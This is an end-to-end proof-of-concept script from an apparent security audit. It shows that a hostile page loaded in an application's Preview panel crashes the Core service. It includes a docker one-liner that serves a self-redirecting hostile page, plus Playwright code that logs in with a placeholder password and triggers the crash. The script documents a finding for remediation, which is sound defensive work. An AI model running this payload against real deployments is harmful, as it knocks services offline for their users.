// End-to-end proof for finding 1, instance A: a hostile page shown in the real Preview
// crashes all of Core. NOT part of `npm test`.
//
// Prerequisites (see live-two-boxes.md for the full build + run):
//   1. The real two-box stack is running (Core on 127.0.0.1:3588, owner audit/…).
//   2. A hostile dev server runs INSIDE the Workspace box on 127.0.0.1:8080, serving a
//      page that navigates itself to path "//". Start it with:
//
//      docker exec -d sinkaudit-workspace-1 node -e \
//        'require("http").createServer((q,r)=>{r.writeHead(200,{"content-type":"text/html"});\
//         r.end("<!doctype html><body>hostile<script>location.href=location.origin+String.fromCharCode(47,47)</script>")}).listen(8080,"127.0.0.1")'
//
// Then: node docs/WORK/audit-2026-12-24/e2e-preview.mjs
// Check: `docker inspect -f '{{.RestartCount}}' sinkaudit-sink-1` goes up by one, and the
// Core log shows "Sink stopped after an unexpected error: TypeError: Invalid URL".
//
// playwright must be importable with a chromium at /opt/pw-browsers/chromium (the audit
// used `npm install playwright` in a scratch dir with PLAYWRIGHT_BROWSERS_PATH set).

import { chromium } from 'playwright';

const B = 'http://127.0.0.1:3588';
const PREV_HOST = '127.0.0.1:3588';
const USER = 'audit';
const PASS = 'made-up-password-for-the-audit-01';

// 1. owner login -> cookie
const login = await fetch(`${B}/api/auth/login`, {
  method: 'POST',
  headers: { origin: B, 'content-type': 'application/json' },
  body: JSON.stringify({ username: USER, password: PASS }),
});
const cookie = login.headers
  .getSetCookie()
  .map((c) => c.split(';')[0])
  .join('; ');

// 2. point Preview at the hostile dev server running inside the Workspace box
const open = await fetch(`${B}/api/preview/open`, {
  method: 'POST',
  headers: { origin: B, 'content-type': 'application/json', cookie, host: PREV_HOST },
  body: JSON.stringify({ url: 'localhost:8080' }),
});
const { url } = await open.json();
console.log('preview URL:', url);

// 3. load it in a sandboxed iframe with Preview's exact attributes, as PreviewPanel does
const browser = await chromium.launch({
  executablePath: '/opt/pw-browsers/chromium',
  args: ['--no-sandbox'],
  headless: true,
});
const ctx = await browser.newContext();
const name = cookie.split('=')[0];
await ctx.addCookies([
  { name, value: cookie.slice(name.length + 1), domain: '127.0.0.1', path: '/' },
]);
const page = await ctx.newPage();
await page.goto(`${B}/`, { waitUntil: 'domcontentloaded' }).catch(() => {});
await page.setContent(
  `<iframe sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-modals allow-downloads"` +
    ` src="${url}" style="width:600px;height:400px"></iframe>`,
);
await page.waitForTimeout(3000);
await browser.close();
console.log('done — now check Core RestartCount and the Core log');
